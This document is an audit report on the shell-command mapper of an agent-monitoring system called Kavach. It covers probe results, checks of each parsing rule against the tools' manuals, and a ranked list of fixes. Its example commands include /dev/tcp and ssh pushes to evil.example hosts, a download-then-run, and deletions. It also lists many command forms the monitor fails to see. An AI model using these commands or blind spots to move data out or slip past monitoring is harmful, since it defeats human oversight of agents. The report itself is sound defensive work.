| `cat 3<> data.txt` | {'progs': ['cat'], 'reads': ['/w/data.txt'], 'skipped': {'not_pathish': 2}, 'parser': 'fallback'} | FAIL | tree-sitter reader rejects it; fallback reads '<' '>' as words; POSIX 2.7.7 opens read-write: no write drawn |
| `find . -name x` | {'progs': ['find'], 'skipped': {'not_pathish': 1}, 'parser': 'reader'} | FAIL | '.' dropped |
| `ls .` | {'progs': ['ls'], 'skipped': {'not_pathish': 1}, 'parser': 'reader'} | FAIL | '.' dropped |
| `cp a.txt .` | {'progs': ['cp'], 'reads': ['/w/a.txt'], 'skipped': {'not_pathish': 1}, 'parser': 'reader'} | FAIL | target '.' dropped |
| `if [ -f x ]; then\n  cat <<EOF\n  y\nEOF\nfi` | {'progs': ['[', 'cat'], 'searched': ['/w/x'], 'parser': 'reader'} | pass |  |
| `for i in $(seq 3); do echo $i; done` | {'progs': ['echo', 'seq'], 'parser': 'reader'} | pass |  |
| `cat a.txt \|& tee b.txt` | {'progs': ['cat', 'tee'], 'reads': ['/w/a.txt'], 'writes': ['/w/b.txt'], 'parser': 'reader'} | pass |  |
| `{ cat a.txt; rm b.txt; } > out.txt` | {'progs': ['cat', 'rm'], 'reads': ['/w/a.txt'], 'writes': ['/w/out.txt'], 'deleted': ['/w/b.txt'], 'parser': 'reader'} | pass |  |
| `python3 x.py && node y.js && ruby z.rb` | {'progs': ['node', 'python3', 'ruby'], 'executed': ['/w/x.py', '/w/y.js', '/w/z.rb'], 'parser': 'reader'} | pass |  |
| `perl -e 'print 1' a.txt` | {'progs': ['perl'], 'parser': 'reader'} | pass |  |
| `bash script.sh arg1` | {'progs': ['bash'], 'executed': ['/w/script.sh'], 'parser': 'reader'} | pass |  |
| `sh ./s.sh` | {'progs': ['sh'], 'executed': ['/w/s.sh'], 'parser': 'reader'} | pass |  |
| `zsh -lc 'curl https://z.example'` | {'progs': ['curl', 'zsh'], 'fetches': ['z.example'], 'fetched_known': ['z.example'], 'parser': 'reader'} | pass |  |
| `cmp -i 5 a.bin b.bin` | {'progs': ['cmp'], 'writes': ['/w/a.bin', '/w/b.bin'], 'parser': 'reader'} | FAIL | precedence bug in the sed -i test: both files drawn as written |
| `xargs -I NAME rm NAME` | {'progs': ['rm'], 'deleted': ['/w/NAME'], 'parser': 'reader'} | FAIL | NAME is the replace string (POSIX xargs -I); drawn as deleting ./NAME |
| `node -c app.js` | {'progs': ['node'], 'executed': ['/w/app.js'], 'parser': 'reader'} | FAIL | node -c only checks syntax; drawn as executed |
| `ack -t perl foo lib` | {'progs': ['ack'], 'searched': ['/w/foo', '/w/lib'], 'parser': 'reader'} | FAIL | ack -t TYPE takes a value; 'perl' taken as the pattern |
| `xh --curl post a.example/api name=x` | {'progs': ['xh'], 'sends': ['a.example'], 'parser': 'reader'} | FAIL | xh --curl prints a curl command, sends nothing; drawn as a send |
| `rsync -av --backup-dir old src/ box.example:/d` | {'progs': ['rsync'], 'reads': ['/w/old', '/w/src'], 'sends': ['box.example'], 'parser': 'reader'} | FAIL | --backup-dir value drawn as a source sent |
| `base64 -i in.bin -o out.txt` | {'progs': ['base64'], 'reads': ['/w/in.bin', '/w/out.txt'], 'parser': 'reader'} | FAIL | macOS base64 -o writes; drawn as read (dialect) |
| `deno app.ts` | {'progs': ['deno'], 'skipped': {'subcommand_not_script': 1}, 'parser': 'reader'} | FAIL | deno: the run subcommand is optional; skipped |
| `pwsh -file script.ps1` | {'progs': ['pwsh'], 'executed': ['/w/ile', '/w/script.ps1'], 'parser': 'reader'} | FAIL | pwsh parameters are case-insensitive; '/w/ile' drawn as executed |
| `unset -f build` | {'progs': ['unset'], 'assigned': {'build': None}, 'parser': 'reader'} | FAIL | -f names a function; recorded as a variable unset |
| `sort --out out.txt in.txt` | {'progs': ['sort'], 'reads': ['/w/in.txt', '/w/out.txt'], 'parser': 'reader'} | FAIL | glibc allows unique abbreviations; out.txt drawn as read |
| `xxd -len 16 in.bin` | {'progs': ['xxd'], 'writes': ['/w/in.bin'], 'skipped': {'not_pathish': 1}, 'parser': 'reader'} | FAIL | single-dash long option split; input drawn as written |
| `doas -C /etc/doas.conf rm x.txt` | {'progs': ['rm'], 'deleted': ['/w/x.txt'], 'parser': 'reader'} | FAIL | doas -C: 'No command is executed'; drawn as deleting x.txt |
| `kubectl --context prod apply -f app.yaml` | {'progs': ['kubectl'], 'parser': 'reader'} | FAIL | 'prod' taken as the sub-command; nothing drawn |

## 4. Table rows against the manuals

Done by four sub-helpers (each opened the saved copies under kavach-data/standards/mapper-rules-sources/ or the
official page, quoted the sentence, and ran every contradicted example through the reader). I re-ran 21 of their
contradicted examples myself (sudo -e, env -S, sh -c -e, doas -C, xargs -I, node -c, deno app.ts, pwsh -file,
unset -f, cmp -i, ack -t, sort --out, xxd -len, base64 -i/-o, `3<>`, find ., curl --output-dir, rsync
--backup-dir, xh --curl, kubectl --context, git host:path): all 21 reproduced. The full row tables are in the
appendix (section 9).

| group | rows | SUPPORTED | PARTLY | NOT IN MANUAL | CONTRADICTED | rows citing no source |
|---|---|---|---|---|---|---|
| A wrappers, runners, interpreters, shellread readings, eval | 94 | 31 | 42 | 1 | 20 | 1 |
| B option tables of file/text programs, `_split_args` | 102 | 54 | 30 | 3 | 15 | 74 |
| C network and remote programs (tables and readings) | 73 | 31 | 34 | 1 | 7 | 25 |
| D program lists, per-program file readings, redirections, path shape tests | 118 | 82 | 16 | 7 | 13 | 62 |
| **total** | **387** | **198** | **122** | **12** | **55** | **162** |

So 198 of 387 rows (51%) say what their manual says; 55 (14%) say something the manual contradicts; 162 rows
(42%) carry no `[src]` at all (almost all in VALUE_OPTS, PATTERN_OPTS, FILE_READ_OPTS / FILE_WRITE_OPTS, the
redirection reading, cd/unset, and the shape tests). Row counts are not comparable with the earlier audits (they
cut rows differently).

Earlier audit (docs/audit-sources-D-interpreters-shell.md, 2 Dec: 105 rows, 53 / 34 / 11 / 7): its 7
contradicted rows, re-checked by probe today:
* here-string to an interpreter (#8): FIXED (`bash <<< 'curl ..'`, `python3 - <<< ".."` read).
* `eval` (#16): FIXED.
* C-style `for (( ))` header substitution (#48): FIXED.
* unquoted here-document body (#66): PARTLY fixed: `$( )` is read, a BACKQUOTE substitution in the body is still
  not read (`cat <<EOF` / `` `curl http://bq.example` `` / `EOF` gives nothing), although shellread's docstring says
  backquotes are read.
* backslash inside double quotes (#75): FIXED for the value; the word is then dropped by `is_pathish` (a
  backslash is in `_PATH_BAD`), e.g. `cat "C:\dir\a.txt"`.
* `${x:-$(cmd)}` (#83): FIXED for `:-`; the pattern forms (`${X#$(..)}`, `${X%%..}`) are still not read (helper A).
* `coproc` (#105): FIXED.
Its 11 NOT FOUND rows: the wrapper, runner, deno/bun, URL-shape and assignment-name rows now cite a source (and
the sub-helpers found several of those rows still wrong, e.g. pixi run, hatch run, yarn exec, bunx, deno); the
URL-argument rule, the 8-round cap and the node/perl quote rule were removed; the program-name shape test was
replaced by POSIX 2.9.1.1. The 4 Dec "mapper-rules-fix" report says all 34 contradicted rows of the 598-row
audit were fixed or outside the Mapper; that held for the rows it listed, but today's row-by-row check finds 55
contradicted rows, most of them in rows that audit never listed (the uncited option tables, the dialect options,
the option-reading of wrappers and runners).

## 5. Consistency: the same idea computed in more than one place

1. **Is this a host?** Six tests, not one.
   - `_text_hosts`, `_literal_hosts`, `whole_value_host`, `_login_host`, `_remote_host`, `_git_remote_host`,
     `_name_host` apply `_HOST_OK` (RFC 1123-shaped name, digits and dots).
   - `_urls` (curl, wget, aria2c) and `_whole_urls` (git, unknown programs, functions, kubectl -f) do NOT: they
     take `host_of()` as is. Result: `{server}`, `%s` and the empty host `?` are drawn as hosts by curl/wget, but
     the same URL in an assignment (`whole_value_host`) or in a file (`staged_hosts`) gives no host.
   - IPv6: `_urls` draws `::1`, `2001:db8::1`; every `_HOST_OK` test rejects them (`:` not allowed), so
     `U=http://[::1]/x` assigned gives host None while `curl http://[::1]/x` gives `::1`.
   - The placeholder research's finding (`{server}`, `%s` disagree) is confirmed.
2. **Which scp-like remote form?** Three regexes: `_REMOTE` (scp, rsync: `user@` optional), `_SCP_SPEC` (git
   push/clone/fetch: `user@` REQUIRED), `_git_remote_host` (git remote add: `user@` optional, also `ssh://`,
   `git://`). So `git remote add up host.example:r.git` stages `host.example`, but `git clone host.example:r.git`
   and `git push ssh://git@host.example/r.git` draw nothing.
3. **Which URL schemes?** `URL_RE` / `_WHOLE_URL`: http, https, ftp, ws, wss. `_git_remote_host` adds ssh:// and
   git://; `_login_host` and `_remote_host` accept any `scheme://` or `scp://`, `rsync://`, `sftp://`. curl's
   other schemes (e.g. `scp://`, `sftp://`, `smtp://`, `telnet://`, `dict://` in curl(1)) are not read by curl's
   branch.
4. **Which file is written?**
   - Shell: `Effects.writes` (+ `staged_writes` in `written_paths()`), minus `attribute_only_writes` for Sigma.
   - Write/Edit tools: agentmap reads `file_path` / `file_paths` from adapters' canonical input; for Edit text
     it calls the OLD `toolshape.write_of` (24 Nov key lists) - a second key table beside adapters.py's.
   - Python: `python -c` writes come from `_python_open_writes` (built-in `open` only), while the ministers'
     Python reader `kavach/py_effects.py` (24 Nov core) reads more (pathlib write_text / write_bytes, os.open, shutil copy, rename, mkdir, unlink). The map
     and the ministers therefore disagree on what a Python program writes.
   - `written_paths()` returns a set for "reader+fallback+partial" reads; only "" / "failed" give None.
5. **Which variables are known?** `_Ctx.vars` (any written-out value) is used ONLY where a host is read
   (`expand`, `expand_all`); `Effects.assigned` keeps only values that are one whole URL (None otherwise);
   `exported_values()` re-reads the text with its own rules for Python programs. So `F=out.txt; echo > "$F"`:
   vars has F, assigned has F=None, the write is skipped as dynamic.
6. **What runs?** `progs` holds base names of: real programs, shell builtins (echo, export, eval, source, `.`,
   `[`, unset), and wrapped programs without their wrapper. `executed` holds script paths. A program run by path
   is drawn executed unless it starts with /usr/, /bin/, /sbin/, /opt/homebrew/, /usr/local/bin/ (no source;
   `/usr/` already covers `/usr/local/bin/`). Builtins and processes are not told apart.
7. **Loopback.** The Mapper has no loopback test at all; `localhost`, `127.0.0.1`, `::1` are drawn as ordinary
   hosts. Any loopback decision is made outside the Mapper (not audited here), so it must use one stated test
   (Python `ipaddress.is_loopback` plus the name `localhost`, RFC 6761 6.3) on the Mapper's strings; the IPv6
   disagreement in item 1 would make `[::1]` behave differently by program.
8. **Tool names.** Two tables name tools: adapters.py (`CLAUDE_MAP`, `GENERIC_MAP`, `NO_EFFECT`,
   `COMMAND_TOOLS`; 91% 30 Nov text) and the Clerk's `clerk_tool_map.json` via toolshape (`is_terminal`).
   agentmap uses both (toolshape for "is this a terminal", adapters for everything else). MCP tools keep only the
   server name; their arguments are read for whole-URL exits only, never for file paths.

## 6. Fidelity claims: what was measured, and what it does not show

| claim | measured how | what it shows | what it does not show |
|---|---|---|---|
| live map = map rebuilt afterwards, 9,901 of 9,901 sessions; 19,882 of 19,905 sub-agents with a parent | mapper-live 7288c16, run replay-full-d, 2-3 Dec, SWE-chat practice-half sessions (docs/mapper-live-report.md; NUMBER-AUDIT problem 8) | the live and offline drawers agree with EACH OTHER | nothing about whether either reads a command correctly; older Mapper (before nc/ncat/socat, staged edges, map union, the 4 Dec rule fixes) |
| exits: S1 97.47% of map exits are real (193/198), S2 96.57% of real exits on the map | mapper-exits-strict, 2 Dec, 400-item unopened final sample, two labellings (99.0% agreement) | hosts the map draws are mostly real exits | S2 counts only real exits that Kavach's own reading names (a shared blind spot is invisible); measured before the 4-5 Dec changes; files, programs and writes were not measured at all |
| clean-up: junk command nodes J0 = 0; reader gives a full tree for 514,032 of 514,675 commands | mapper-clean 0084d11, 1 Dec, 9,901 sessions | the tree-sitter reader accepts almost every command | "parsed" is not "read correctly"; today's 55 contradicted rows all come from fully parsed commands |
| "live = offline" and "0 verdicts changed" after the 4 Dec rule fixes (275 + 1,323 MonitoringBench units; 546 SWE-chat sessions) | docs/mapper-rules-fix-report.md | the fixes did not break agreement or move verdicts | per the brief, "0 changed" is not a success check |
| tests: tests/test_mapper_rules_fix.py etc. | unit tests | the cited rows behave as their authors read them | rows with no `[src]` (162) and the 55 contradicted rows were never given a positive / twin test from the manual |

To re-measure on the frozen version (not run here): (1) the 147 probes of section 3 plus one positive and one
benign twin from the manual for every row of section 9, as a test file; (2) live = offline and exits S1/S2 on the
frozen commit, same samples, reported beside the 2-3 Dec numbers; (3) a new FILE fidelity measure (writes and
executed paths, the TargetFilename the Sigma evaluator will use) with its own plan and labelled sample - none
exists; (4) the share of calls whose parser is not "reader" and the skip reasons, so the "cannot see" rate is known.

## 7. Issue list, most serious first

Size: S = under a day, M = one to three days, L = more. "old" = text from 30 Nov or earlier; "new" = 1 Dec on.

| # | file, function | made-up example -> what the Mapper gives | old/new | manual | fix (two sentences) | size |
|---|---|---|---|---|---|---|
| 1 | shellparse.py `Effects`, `parse_shell` | `sh -c "curl -o /tmp/p https://a.example/p"` -> progs {curl, sh}, writes {/tmp/p}: which command wrote what is lost; wrappers stripped (no sudo/nohup process) | old shape (30 Nov) | Sigma process_creation / file_event need Image, CommandLine, TargetFilename per process | Keep a per-process list (program word, argument words with dynamic marks, its own reads/writes/hosts, builtin or not, started by which wrapper) beside the sets. Base it on `SimpleCommand`, add byte spans from the tree-sitter nodes. | M |
| 2 | shellparse.py `_urls`, `_whole_urls` | `curl https://{server}/api` -> host `{server}`; `curl "http://%s/upload"` -> `%s`; `curl http:///x` -> `?` | old | RFC 3986 3.2.2 (reg-name), RFC 6570 | Use one host test for every reader (Python `ipaddress`, else RFC 1123 name), with IPv6 literals accepted. A URL whose host fails is "cannot see", recorded as a skip. | S |
| 3 | shellparse.py `_Ctx.expand` / `add` | `F=out.txt; echo hi > "$F"` -> skipped dynamic; `for f in a.txt b.txt; do rm "$f"; done` -> nothing | old/new | POSIX 2.6.2 parameter expansion, 2.9.4 for loop | Put written-out variable values and loop items into path words too, as already done for hosts. Keep "dynamic" only when the value is not written out. | S |
| 4 | shellparse.py `_strip_wrappers`, `WRAPPERS`, `RUNNERS`, `INTERPRETERS` | `sudo -e notes.txt` -> program notes.txt; `doas -C f rm x` -> deletes x; `env -S 'rm x'` -> nothing, no skip; `sh -c -e 'rm x'` -> program `-e`; `xargs -I N rm N` -> deletes ./N; `node -c app.js`, `sh -n`, `ruby -c`, `php -l` -> executed; `deno app.ts` -> skipped; pixi/hatch/yarn/bunx rows wrong (20 contradicted rows, group A) | old shape, rows cited 3-4 Dec | sudo(8), doas(1), GNU env, POSIX sh, POSIX xargs, node/ruby/php/deno docs | Re-derive each wrapper and interpreter row from its synopsis, including options that mean "run nothing" (edit, list, check syntax) and options that take the command as a string. A form not in the manual gives a skip reason, never a guessed program. | M |
| 5 | shellparse.py `is_pathish`, `_NUMERIC`, `_PATH_BAD`, `_Ctx.add` | `find . -name x`, `ls .`, `cp a.txt .`, `rm -rf .` -> `.` dropped; `cat 'my file.txt'`, `'[id].tsx'`, `'notes!.txt'` -> dropped; quoted glob characters treated as globs | old (30 Nov) | POSIX XBD definitions of filename and pathname (row D3.3: only NUL and `/` are excluded) | Drop a word only for a reason the shell gives (unquoted glob, unknown expansion), using the `quoted` flag; accept `.` and `..`. Remove the character shape test. | S |
| 6 | shellparse.py curl / wget branches, `FILE_WRITE_OPTS` | `curl -O URL`, `wget URL`, `wget -P dl URL` -> no write; `curl --output-dir out -o f.txt` -> writes ./f.txt | old (no `[src]` for curl/wget at all) | curl(1) -O, --output-dir; GNU wget -P and default file name | Add curl and wget to the register and draw the file each saves (name from the URL path as the manuals state; the directory of --output-dir / -P). Download-then-run (AN0993, T1105) depends on it. | S |
| 7 | shellparse.py git branch, `_SCP_SPEC`, `_whole_urls` | `git clone host.example:r.git`, `git push ssh://git@evil.example/r.git` -> nothing | old/new mix | git URLS section (scp-like `[user@]host:path`; ssh://, git://) | Use `_git_remote_host` for every git sub-command's URL operands. One remote-form reader for scp, rsync, sftp and git. | S |
| 8 | shellparse.py `_interpret` redirections | `echo hi > /dev/tcp/evil.example/80` -> file write, no send | old | bash Redirections (/dev/tcp/host/port, /dev/udp) | Read `/dev/tcp/HOST/PORT` and `/dev/udp/..` targets as a connection (send for output). | S |
| 9 | shellparse.py `_fallback_commands`, `_REDIR` | `cat 3<> data.txt` -> reader rejects, fallback reads `<`, `>` as words, no write; `_REDIR.match(s, i)` with `^` never matches past the line start | old (30 Nov), hand-written tokenizer where a parser exists | POSIX 2.7.7; brief point 2 | Retire the fallback tokenizer: a text the tree-sitter reader rejects is "not read", recorded as such. Separately, `<>` must be a read and a write. | S |
| 10 | shellparse.py `_interpret` sed -i test | `cmp -i 5 a.bin b.bin` -> both written (any program with `-i...` as an option value) | old | GNU cmp -i | Bracket the condition so it applies to sed / gsed only. One-line fix with a test. | S |
| 11 | shellparse.py VALUE_OPTS / DIALECT_OPTS (162 rows without `[src]`; 15 contradicted in group B) | `ack -t perl foo lib`, `yq -f extract ..` (two different yq programs mixed), `sort --out o i`, `xxd -len 16 in`, macOS `cp -S`, `ls -T`, `base64 -i/-o`, `sed -i .bak`, `batcat -l python notes` | old (30 Nov), not re-derived | each tool's manual (group B table) | Give every row a `[src]` and re-derive it, putting edition-dependent options in DIALECT_OPTS (as the code's own rule says). Unique long-option abbreviations (glibc) must be read or skipped. | M |
| 12 | shellparse.py silent cases | `curl $UNSET/x`, `curl "$URL"`, `env -S '..'` -> nothing and no skip | old | - | Record a skip whenever a program that contacts or writes has an operand the Mapper could not read. Then a "cannot see" ask is possible. | S |
| 13 | shellparse.py network rows (7 contradicted, group C) | `xh --curl post ..` -> send (prints only); `rsync --backup-dir old src/ h:/d` -> `old` sent; `kubectl --context prod apply -f a.yaml` -> nothing; `aria2c -R URL` -> no host; `curl --expand-data` -> fetch not send | mixed | xh(1), rsync(1), kubectl, aria2c, curl(1) | Re-derive the option sets from each manual; add the missing value options (rsync, kubectl globals). Draw send for every curl `--expand-*` data option. | S |
| 14 | adapters.py / toolshape.py | Edit text read through `toolshape.write_of` (24 Nov key lists); tool names in two tables (adapters 91% 30 Nov, Clerk table) | old | the agent hosts' tool docs (already in register for some) | One tool table (the Clerk's, which cites each row) used by both the map and the ministers. Retire `write_of` and the 24 Nov key lists from the map path. | M |
| 15 | shellparse.py `_python_open_writes` vs py_effects.py | `python3 -c "from pathlib import Path; Path('x').write_text('y')"` -> no write in the map (py_effects names it) | py_effects core 24 Nov (old) | Python docs (pathlib, os, shutil) | Decide one Python reader for both; py_effects' old core must be re-derived from the Python docs before it is used. Until then report the disagreement. | M |
| 16 | shellread.py here-document body | backquote substitution in an unquoted here-document body not read (docstring says it is) | new | POSIX 2.7.4 | Read backquote substitutions as `$( )` is read. Fix the docstring if not. | S |
| 17 | shellparse.py cd / unset / source / truncate / tar old style (group D) | `cd -` / bare `cd` keep the old cwd; `unset -f f` unsets a variable; `source -p lib x` executes `lib`; `truncate -r ref f` writes ref; `tar cTf list out.tar` swaps files | old | POSIX cd, unset; bash source; GNU truncate; GNU tar | Read each per its manual (cwd unknown after `cd -` or bare `cd`; `-f` names functions; tar letters per tar.texi). Each is small. | S |
| 18 | docs/fix-batch-plan.md N1, N2 | calls shellparse/adapters/agentmap "new" from plain blame | - | git history (bab73cb, 30 Nov) | Correct the dates using blame that follows moves. Let the owner rule whether 30 Nov 23:50 is "before the cut-off". | S |

## 8. What must be true to sign off gate 4

1. The owner rules on the date question (section 1). If 30 Nov counts as old, every 30 Nov row and function the
   Mapper still uses is re-derived from a manual or removed (adapters tool tables, the fallback tokenizer, the
   shape tests, the uncited option tables, toolshape `write_of`, py_effects' 24 Nov core).
2. Every row of the wrapper, interpreter, runner, option and per-program tables cites a source, and none is
   CONTRADICTED by it (today: 55 contradicted, 162 uncited). Each row has a positive test and a benign twin taken
   from its manual's own wording or examples.
3. One host test, one remote-form reader, one variable expansion used for hosts AND paths (section 5 items 1-5).
4. Every case the Mapper cannot read records a reason (no silent empty result), and `written_paths` returns None,
   not a set, when the text was not read in full.
5. The Mapper returns per-process records (program word, argument words, own files and hosts, builtin flag,
   wrapper) so Image, CommandLine and TargetFilename can be given per process; their limits (no PATH resolution,
   expansions unknown) are stated in the evaluator's own plan.
6. The 147 probes of section 3 pass (or each remaining fail is written as "uncovered" with its manual), and the
   fixture tests 4.1-4.8 of the fix-batch plan pass.
7. Fidelity is re-measured on the frozen commit (section 6), including a first measure of file and program
   fidelity, reported beside the 2-3 Dec numbers and never as "0 verdicts changed".

## 9. Appendix: the full row tables (sub-helper files, unedited)

Verdict words: SUPPORTED / PARTLY / NOT IN MANUAL / CONTRADICTED. Line numbers refer to kavach-joined 6ea2f92.

### rows-A-wrappers-interpreters

### Row check A: wrappers, runners, interpreters, shellread readings

Code: kavach/lineage/shellparse.py and shellread.py in the `joined` worktree (read only). Manuals: saved copies in the
manuals backup folder (`manuals/B/pages/...`, named per row) unless the row says "fetched" or "not opened".
Reader outputs below come from running `parse_shell(cmd, '/w')` on made-up commands.

#### 1. WRAPPERS (shellparse.py:437-457) with `_strip_wrappers` (shellparse.py:766-815)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| W-sudo-prog | shellparse.py:438 | sudo runs another program as its operand | SUDO-MAN | sudo.man.in, SYNOPSIS + DESCRIPTION | "allows a permitted user to execute a command as the superuser" | SUPPORTED | |
| W-sudo-opts | shellparse.py:438 | value options -a -C -c -D -g -h -p -R -r -t -T -u | SUDO-MAN | sudo.man.in, SYNOPSIS | "[-C num] ... [-D directory] ... [-T timeout] [-u user]" | PARTLY | All 12 listed are in the synopsis with a value. MISSING `-U user` (synopsis of the `-l` form: "[-U user]"). `sudo -l -U alice cat x.txt` -> reader yields progs=['alice']. `-h` is both "-h, --help" (flag, exits) and "-h host"; the reader always takes the next word: `sudo -h` alone yields nothing (fine). |
| W-sudo-assign | shellparse.py:794 | sudo words with `=` are skipped as assignments | SUDO-MAN | sudo.man.in, SYNOPSIS | "[VAR=value] [-i \| -s] [command [arg ...]]" | SUPPORTED | `sudo FOO=1 cat x.txt` -> reads x.txt. |
| W-sudo-e | shellparse.py:438 (flag not handled) | `-e` is taken as a plain flag; the next word is the program | SUDO-MAN | sudo.man.in, OPTIONS -e | "Edit one or more files instead of running a command." | CONTRADICTED | `sudo -e notes.txt` -> reader yields progs=['notes.txt']; manual: notes.txt is a file edited (written), no program runs. `sudoedit notes.txt` (same mode, own name) -> progs=['sudoedit'], file not drawn. |
| W-sudo-l | shellparse.py:438 (flag not handled) | `-l` is taken as a plain flag; the command after it runs | SUDO-MAN | sudo.man.in, OPTIONS -l | "If a command is specified and is permitted ... the fully-qualified path ... is displayed" | CONTRADICTED | `sudo -l rm x.txt` -> reader yields deleted=x.txt, progs=['rm']; manual: sudo only lists (displays) the command, nothing is removed. |
| W-sudo-v | shellparse.py:438 | `-v` alone: nothing runs | SUDO-MAN | sudo.man.in, OPTIONS -v | "extends the sudo timeout ... but does not run a command" | SUPPORTED | `sudo -v` -> empty. |
| W-sudo-k | shellparse.py:438 | `-k` with a command: the command runs | SUDO-MAN | sudo.man.in, OPTIONS -k | "When used in conjunction with a command ... ignore the user's cached credentials" | SUPPORTED | command still runs; `sudo -k cat x.txt` -> reads x.txt. |
| W-sudo-s-i | shellparse.py:438 | `-s` / `-i` are flags; the command after them is read as the program | SUDO-MAN | sudo.man.in, OPTIONS -s, -i | "it is passed to the shell as a simple command using the -c option" | PARTLY | The command still runs, through the target shell with `-c` and each character escaped; reading it as the program directly gives the same files. The shell itself (from SHELL or the passwd entry) is not drawn as a program. |
| W-sudo-dashdash | shellparse.py:792 | `--` is dropped as a flag | SUDO-MAN | sudo.man.in, OPTIONS `--` | "The -- is used to delimit the end of the sudo options." | SUPPORTED | `sudo -- cat x.txt` -> reads x.txt. Note: the loop does not stop at `--`; a later word starting with `-` after `--` would still be dropped (no real program name starts with `-`, so low impact). |
| W-doas-prog | shellparse.py:439 | doas runs another program | DOAS-MAN | doas.html (man.openbsd.org copy), DESCRIPTION | "The doas utility executes the given command as another user." | SUPPORTED | |
| W-doas-opts | shellparse.py:439 | value options -a -C -u | DOAS-MAN | doas.html, SYNOPSIS | "[-Lns] [-a style] [-C config] [-u user] command" | SUPPORTED | complete per synopsis. |
| W-doas-C | shellparse.py:439 | after `-C config` the command runs | DOAS-MAN | doas.html, -C | "will also perform command matching ... No command is executed." | CONTRADICTED | `doas -C /etc/doas.conf rm x.txt` -> reader yields deleted=x.txt, progs=['rm']; manual: only checks the rule and prints permit/deny. The config file read is also not drawn. |
| W-doas-L | shellparse.py:439 | `-L` alone runs nothing | DOAS-MAN | doas.html, -L | "then immediately exit. No command is executed." | SUPPORTED | `doas -L` -> empty. |
| W-nohup | shellparse.py:440 | nohup runs its operand; no value options | POSIX-NOHUP | posix-nohup.html, SYNOPSIS | "nohup utility [argument...]" | PARTLY | Running the operand is supported. The manual also says output may be appended to `nohup.out` in the current directory when standard output is a terminal; that write is not drawn (our choice, not stated in the row). |
| W-sshpass-prog | shellparse.py:441 | sshpass runs a command operand | SSHPASS-MAN, SSHPASS-SOURCE | sshpass.1 (fetched, sourceforge raw), SYNOPSIS | "[-f filename \| -d num \| -p password \| -e[env_var]] [options] command arguments" | SUPPORTED | |
| W-sshpass-opts | shellparse.py:441 | value options -f -d -p -P | SSHPASS-MAN | sshpass.1 (fetched), Options | "-p ... The password is given on the command line." | SUPPORTED | `-e` takes an optional value written joined (`-e[env_var]`), so treating `-e` as a flag is right: `sshpass -e ssh host1` -> sends host1. Note: `-f filename` names a file that is read (the password); it is skipped, not drawn as a read (our choice). main.c getopt string not opened. |
| W-time-prog | shellparse.py:442 | time runs its operand; no value options | POSIX-TIME | posix-time.html, SYNOPSIS | "time [-p] utility [argument...]" | PARTLY | Right for POSIX (`-p` is a flag). The macOS `/usr/bin/time` page (macos-time.man.txt) has "[-o file]": `/usr/bin/time -o out.txt cat x.txt` -> reader yields progs=['out.txt'] and drops the read of x.txt; out.txt is written. Missing `-o` (macOS, also GNU time; GNU time page not opened). |
| W-command-prog | shellparse.py:443 | command runs its operand; no value options | POSIX-COMMAND | posix-command.html, SYNOPSIS | "command [-p] command_name [argument...]" | SUPPORTED | |
| W-command-v | shellparse.py:788 | `command -v x` / `-V` runs nothing | POSIX-COMMAND | posix-command.html, SYNOPSIS | "command [-p][-v\|-V] command_name" | PARTLY | Only checks the word right after `command`. `command -p -v rm x.txt` -> reader yields deleted=x.txt, progs=['rm']; manual: with -v it only describes the name. `command -pv rm` -> progs=['rm'] (nothing runs). |
| W-builtin | shellparse.py:444 | builtin runs its operand | BASH-BUILTINS | bash.1, SHELL BUILTIN COMMANDS: builtin | "Execute the specified shell builtin shell-builtin" | PARTLY | Operand is a shell builtin, never an outside program; reading the rest as a command is fine. `builtin -v`-style check at :788 is our own (bash builtin has no -v; not stated). |
| W-exec | shellparse.py:445 | exec runs its operand; `-a` takes a word | BASH-BUILTINS (also ZSH-GRAMMAR has the same synopsis) | bash.1, exec; zsh-grammar.html, Precommand Modifiers | "exec [-cl] [-a name] [command [arguments]]" | SUPPORTED | `-c` (empty environment) and `-l` (login dash) are flags and do not change what runs: `exec -c cat x.txt` -> reads x.txt. `exec 3>out.txt` (no command) -> writes out.txt, right. |
| W-env-prog | shellparse.py:446 | env runs its operand; `NAME=value` words skipped | POSIX-ENV, GNU-ENV, ENV-MACOS | coreutils.texi, env invocation | "The first operand that does not contain the character = specifies the program" | SUPPORTED | `env -i FOO=1 cat x.txt` -> reads x.txt; `env -` -> dropped as a flag, right (GNU: "-, -i, --ignore-environment"). |
| W-env-opts | shellparse.py:446 | value options -u -C -S -P -a | GNU-ENV, ENV-MACOS | coreutils.texi env options; macos-env.man.txt SYNOPSIS | "env [-iv] [-C altwd] [-P altpath] [-S string] [-u name]" | PARTLY | All five take a value (-a, -u, -C, -S in GNU; -C -P -S -u on macOS). MISSING nothing that names a program by itself. Long form `--env0-from=file` (GNU) reads a file; written with `=`, so it is dropped safely, but the read is not drawn. |
| W-env-S | shellparse.py:446 + :803 | `-S string` value is dropped as one word | GNU-ENV, ENV-MACOS | coreutils.texi -S; macos-env.man.txt "Details of -S" | GNU: "split the single string into multiple arguments"; macOS: "process each ... as separate arguments to the env utility" | CONTRADICTED | The -S string IS the command line. `env -S 'rm x.txt'` -> reader yields nothing (no skip noted either); manual: rm runs on x.txt. Same for joined `env -S'rm x.txt'`. |
| W-env-C | shellparse.py:446 | `-C dir` value dropped; later paths resolved against the old directory | GNU-ENV, ENV-MACOS | macos-env.man.txt -C; coreutils.texi -C | "Change to the specified alternate working directory before executing" | CONTRADICTED | `env -C /tmp cat x.txt` -> reader yields reads=/w/x.txt; manual: the file read is /tmp/x.txt. Same pattern: `sudo -D dir` (sudo.man.in "-D directory"), `conda run --cwd dir` (row R-conda). |
| W-nice | shellparse.py:447 | nice runs its operand; `-n` takes a word | POSIX-NICE | posix-nice.html, SYNOPSIS | "nice [-n increment] utility [argument...]" | SUPPORTED | Old form `-10`: macos-nice.man.txt "The traditional -increment option has been deprecated but is still supported"; coreutils.texi "obsolete option syntax -adjustment". Reader drops `-10` as a flag: `nice -10 cat x.txt` -> reads x.txt (right). |
| W-timeout | shellparse.py:448 + :812 | `-k` `-s` take a word, then one duration word dropped | POSIX-TIMEOUT | posix-timeout.html, SYNOPSIS | "timeout [-fp] [-k time] [-s signal_name] duration utility" | SUPPORTED | `--signal=KILL`, `-sKILL`, `-k 2 5` all handled (tested). GNU long forms `--kill-after`, `--signal` with a space (coreutils.texi writes them with `=`) would drop one word too few: `timeout --signal KILL 5 cat x.txt` would take KILL as... (not tested; GNU page writes `=`, so not a manual contradiction). |
